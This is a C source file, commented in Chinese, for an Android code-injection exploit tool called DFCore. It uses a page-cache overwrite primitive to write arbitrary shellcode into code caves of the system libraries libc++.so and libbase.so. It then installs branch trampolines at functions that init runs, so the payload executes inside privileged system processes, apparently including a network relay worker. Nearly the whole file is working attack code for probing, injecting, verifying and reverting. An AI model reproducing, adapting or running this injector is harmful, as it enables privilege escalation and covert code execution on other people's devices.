/*
 * injector.c — DFCore 通用注入器
 *
 * 把注入逻辑从"只认识某一个固定载荷"抽出来，改成接受
 * struct df_payload。核心流程不变（ESP 页缓存覆写），
 * 这里只做接口抽象：
 *
 *   df_probe()   只测量：每个候选库有没有符号、cave 有多大
 *   df_inject()  按 cave 大小校验载荷后执行两段式写入
 *   df_revert()  撤销
 *
 * 之所以把"测量"和"写入"分开，是因为 cave 大小随设备/ROM 变化
 * （libc++.so 与 libbase.so 各一次机会），调用方需要先知道能放什么。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/stat.h>

#include "payload.h"

/* exp.c 提供的底层能力（保持原实现不变，只暴露出来） */
extern int dfcore_find_hook_target(const char *lib, const char *sym,
                                   uint64_t *hook, uint64_t *payload,
                                   uint32_t *first_insn, size_t shellcode_size);
/* 4 参数：zero_first 的语义在移除 crash_dump 桥时一并消失了，别再带回来。 */
extern int dfcore_patch_file_cbc(const char *path, const char *data,
                                 size_t len, size_t off);
extern void dfcore_trigger_orphan(void);

/* ── 目标库表 ────────────────────────────────────────────────────── */
struct df_target {
    const char *lib;
    const char *sym;
};

/* 顺序：libc++ 优先，libbase 兜底。
 *
 * libc++ 的 sentry 构造在 init 回收孤儿进程时会走到，实测可靠；
 * libbase 的 LogMessage 析构同样是 init 日志路径的一部分，作为备选。 */
static const struct df_target g_targets[] = {
    { "/system/lib64/libc++.so",
      "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_" },
    { "/system/lib64/libbase.so",
      "_ZN7android4base10LogMessageD1Ev" },
};
#define DF_TARGET_COUNT ((int)(sizeof(g_targets) / sizeof(g_targets[0])))

/* ── 上一次注入的恢复信息 ────────────────────────────────────────── */
static struct {
    const char *lib;
    size_t      tramp_aligned;
    uint8_t     tramp_orig[16];
    size_t      shell_off;
    uint32_t    shell_padded;
    char        shell_orig[8192];
    int         valid;
} g_restore;

/* 载荷补齐到 16 字节倍数 */
static char *df_pad16(const uint8_t *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}

/* ── df_probe ────────────────────────────────────────────────────── */
int df_probe(struct df_cave_info *out, int max) {
    if (!out || max <= 0) return 0;

    int n = 0;
    /* 探测每个候选库能塞下多大的载荷。
     *
     * dfcore_find_hook_target 只回答"给我 N 字节，放得下吗"，所以这里
     * 用一个上界二分，把答案收敛到 16 字节粒度。每次探测都会重新解析
     * ELF 并扫描 cave，因此只在 probe 命令里这么做，注入路径直接用
     * 真实载荷长度问一次。 */
    for (int i = 0; i < DF_TARGET_COUNT && n < max; i++) {
        uint64_t hook_off = 0, cave_off = 0;
        uint32_t first_insn = 0;

        out[n].lib       = g_targets[i].lib;
        out[n].found     = 0;
        out[n].cave_size = 0;
        out[n].cave_off  = 0;
        out[n].hook_off  = 0;

        /* 先确认符号存在：用一个最小尺寸探一次 */
        int rc = dfcore_find_hook_target(g_targets[i].lib, g_targets[i].sym,
                                         &hook_off, &cave_off, &first_insn, 16);
        if (rc != 0) {
            printf("[probe] %s: no usable cave\n", g_targets[i].lib);
            n++;
            continue;
        }

        /* 已确认 >=16。二分找上界：最大探到 64 KiB，够放下任何载荷。 */
        uint32_t lo = 16, hi = 16;
        while (hi < 65536) {
            uint32_t probe = hi * 2;
            uint64_t h2 = 0, c2 = 0;
            uint32_t f2 = 0;
            if (dfcore_find_hook_target(g_targets[i].lib, g_targets[i].sym,
                                        &h2, &c2, &f2, probe) != 0)
                break;
            lo = probe;
            hi = probe;
        }
        /* hi 放得下，hi*2 放不下（或到了上限）。在 [hi, hi*2) 内二分。 */
        if (hi < 65536) {
            uint32_t bad = hi * 2 > 65536 ? 65536 : hi * 2;
            while (bad - hi > 16) {
                uint32_t mid = (hi + bad) / 2;
                mid &= ~15u;                 /* 16 字节对齐 */
                if (mid <= hi) break;
                uint64_t h3 = 0, c3 = 0;
                uint32_t f3 = 0;
                if (dfcore_find_hook_target(g_targets[i].lib, g_targets[i].sym,
                                            &h3, &c3, &f3, mid) == 0) {
                    hi = mid;
                } else {
                    bad = mid;
                }
            }
        }
        (void)lo;

        out[n].found     = 1;
        out[n].cave_off  = cave_off;
        out[n].hook_off  = hook_off;
        out[n].cave_size = hi;
        printf("[probe] %s: hook=0x%lx cave=0x%lx fits %u bytes\n",
               g_targets[i].lib, (unsigned long)hook_off,
               (unsigned long)cave_off, hi);
        n++;
    }
    return n;
}

/* ── df_inject ───────────────────────────────────────────────────── */
static int df_inject_one(const struct df_target *t, const struct df_payload *p,
                         struct df_inject_result *out) {
    const uint32_t BRANCH = 0x14000000;

    if (!p || !p->data || p->len == 0 || p->entry_off >= p->len)
        return DF_ERR_ARGS;

    size_t padded = 0;
    char *buf = df_pad16(p->data, p->len, &padded);
    if (!buf) { printf("inject: pad16 alloc failed\n"); return DF_ERR_IO; }

    if (padded > sizeof(g_restore.shell_orig)) {
        printf("inject: payload too large to save (%zu)\n", padded);
        free(buf);
        return DF_ERR_TOO_LARGE;
    }

    uint64_t hook_off = 0, cave_off = 0;
    uint32_t first_insn = 0;
    printf("inject: probing %s for %s (need %zu bytes)\n", t->lib, p->name, padded);

    /* 关键：把载荷真实长度传下去，让 find_code_cave 判断能否放下 */
    int rc = dfcore_find_hook_target(t->lib, t->sym,
                                     &hook_off, &cave_off, &first_insn,
                                     padded);
    if (rc != 0) {
        printf("inject: %s - no symbol or no code cave large enough\n", t->lib);
        free(buf);
        return DF_ERR_NO_SYMBOL;
    }

    uint32_t hook_insn = BRANCH |
        (((cave_off + p->entry_off - hook_off) >> 2) & 0x3ffffff);

    /* 已经注入过的检测。
     *
     * 不能只比较"本次算出的跳转目标"：上一次注入时 cave 的位置可能不同，
     * 于是目标不同、比较失败，代码会把上一次留下的 b 指令当成"原指令"
     * 保存起来。还原时就会把 b 指令写回 hook 点，形成自跳死循环，init
     * 立刻卡死。
     *
     * 任何 b 指令（opcode 000101）出现在 hook 点都说明已被改写过：
     * 这里直接拒绝，并提示用户先还原或重启。 */
    if ((first_insn & 0xfc000000u) == BRANCH) {
        if (first_insn == hook_insn) {
            printf("inject: %s already patched by this build, nothing to do\n", t->lib);
        } else {
            printf("inject: %s already patched (by an earlier run, different target)\n",
                   t->lib);
            printf("inject: refusing to overwrite - the original instruction is lost\n");
            printf("inject: reboot to clear the page cache, then inject again\n");
        }
        free(buf);
        return DF_ERR_NO_SYMBOL;
    }

    /* 跳回槽由 payload 显式给出（jmp_back_off），不是"载荷末尾"。
     *
     * 之前用 padded - 4 的假设是错的：worker 代码可能排在 frame 之后，
     * 于是跳回指令被写进了 worker 中间，而 frame 里的占位符从未被覆盖。
     * 那次事故的表现就是 b . 无限自跳。
     *
     * 现在按 ABI 里声明的偏移写，写入后还会回读校验。 */
    if (p->jmp_back_off + 4 > padded || p->saved_insn_off + 4 > padded) {
        printf("inject: slot offset out of range (saved=%u jmp=%u, payload=%zu)\n",
               p->saved_insn_off, p->jmp_back_off, padded);
        free(buf);
        return DF_ERR_ARGS;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (cave_off + p->jmp_back_off)) >> 2 & 0x3ffffff);
    *(uint32_t *)&buf[p->jmp_back_off] = jmpback;

    /* 被覆盖的原指令放回 frame_first_inst_copy，返回时先执行它 */
    *(uint32_t *)&buf[p->saved_insn_off] = first_insn;

    /* 填参数槽（如果载荷要求） */
    if (p->arg_off && p->arg_data && p->arg_len) {
        if (p->arg_len + 1 > p->arg_max) {
            printf("inject: argument too long (%u > %u)\n", p->arg_len, p->arg_max);
            free(buf);
            return DF_ERR_ARGS;
        }
        memcpy(buf + p->arg_off, p->arg_data, p->arg_len);
        buf[p->arg_off + p->arg_len] = '\0';
    }

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(t->lib, O_RDONLY);
    if (fd < 0) {
        printf("inject: open %s failed: %s\n", t->lib, strerror(errno));
        free(buf);
        return DF_ERR_IO;
    }
    int ok = pread(fd, g_restore.shell_orig, padded, (off_t)cave_off) == (ssize_t)padded
          && pread(fd, g_restore.tramp_orig, 16, (off_t)aligned) == 16;
    close(fd);
    if (!ok) {
        printf("inject: pread %s save failed\n", t->lib);
        free(buf);
        return DF_ERR_IO;
    }

    g_restore.lib          = t->lib;
    g_restore.shell_off    = cave_off;
    g_restore.shell_padded = (uint32_t)padded;
    g_restore.tramp_aligned = aligned;
    g_restore.valid        = 1;

    printf("inject: %s <- %s (%zu bytes at 0x%lx)\n",
           t->lib, p->name, padded, (unsigned long)cave_off);
    int r1 = dfcore_patch_file_cbc(t->lib, buf, padded, cave_off);
    free(buf);
    if (r1) {
        printf("inject: shellcode write failed: %d\n", r1);
        return DF_ERR_IO;
    }

    /* ── 写入后校验 ──────────────────────────────────────────────
     *
     * 这一层是事故换来的：曾经因为 jmpback 用未对齐长度计算，跳回指令
     * 落进了 padding，cave 里留下占位符，init 与 system_server 直接
     * 卡死在原地自跳。
     *
     * 校验两点，任何一条不成立就立刻放弃并提示重启（页缓存是易失的）：
     *   1. cave 末尾 4 字节必须是指向我们算好的那条 b 指令
     *   2. first_inst_copy 处必须是读到的原始指令
     */
    {
        int vfd = open(t->lib, O_RDONLY);
        if (vfd < 0) {
            printf("inject: verification open failed: %s\n", strerror(errno));
            return DF_ERR_IO;
        }
        uint32_t check[2] = { 0, 0 };
        ssize_t n1 = pread(vfd, &check[0], 4, (off_t)(cave_off + p->jmp_back_off));
        ssize_t n2 = pread(vfd, &check[1], 4, (off_t)(cave_off + p->saved_insn_off));
        close(vfd);

        if (n1 != 4 || check[0] != jmpback) {
            printf("inject: VERIFY FAILED - jump-back not in place at +%u\n", p->jmp_back_off);
            printf("inject:   expected 0x%08x, found 0x%08x\n", jmpback, check[0]);
            printf("inject: do NOT run this hook; reboot to clear the page cache\n");
            return DF_ERR_IO;
        }
        if (n2 != 4 || check[1] != first_insn) {
            printf("inject: VERIFY FAILED - original instruction not saved\n");
            printf("inject:   expected 0x%08x, found 0x%08x\n", first_insn, check[1]);
            printf("inject: do NOT run this hook; reboot to clear the page cache\n");
            return DF_ERR_IO;
        }
        printf("inject: verified (jump-back 0x%08x, original 0x%08x)\n",
               check[0], check[1]);
    }

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, g_restore.tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("inject: %s <- trampoline (16 bytes)\n", t->lib);
    int r2 = dfcore_patch_file_cbc(t->lib, (char *)blk, 16, (size_t)aligned);
    if (r2) {
        printf("inject: trampoline write failed: %d\n", r2);
        return DF_ERR_IO;
    }

    if (out) {
        out->lib            = t->lib;
        out->hook_off       = hook_off;
        out->cave_off       = cave_off;
        out->cave_size      = (uint32_t)padded;
        out->payload_padded = (uint32_t)padded;
    }
    return DF_OK;
}

int df_inject(const struct df_payload *p, struct df_inject_result *out) {
    if (!p) return DF_ERR_ARGS;

    int last = DF_ERR_NO_SYMBOL;
    for (int i = 0; i < DF_TARGET_COUNT; i++) {
        int rc = df_inject_one(&g_targets[i], p, out);
        if (rc == DF_OK) return DF_OK;
        last = rc;
        /* 只有"未写入"类失败才值得换下一个库 */
        if (rc == DF_ERR_IO) {
            printf("inject: aborting, %s may be partially modified\n",
                   g_targets[i].lib);
            return rc;
        }
    }
    return last;
}

/* ── df_revert ───────────────────────────────────────────────────── */
void df_revert(void) {
    if (!g_restore.valid) return;

    /* 只恢复 hook 点那 16 字节，绝不碰 cave。
     *
     * cave 里装的是正在运行的 worker 代码。把 cave 覆写回 libc++ 的原始
     * 内容，等于在 worker 脚下抽掉地板：accept 返回后下一条指令就是垃圾，
     * worker 立刻 SIGSEGV，监听套接字随进程消失，客户端从 ECONNREFUSED
     * 变成彻底连不上。这正是 "restore: done (relay keeps running)" 之后
     * 立刻 Connection reset 的原因。
     *
     * cave 本身是 .so 里的空闲区域，没有任何正常代码会执行到那里；
     * hook 点恢复之后它就是一具无害的尸体，留在页缓存里到下次重启为止。 */
    printf("revert: restoring hook point in %s\n", g_restore.lib);
    dfcore_patch_file_cbc(g_restore.lib, (char *)g_restore.tramp_orig, 16,
                          g_restore.tramp_aligned);

    g_restore.valid = 0;
}
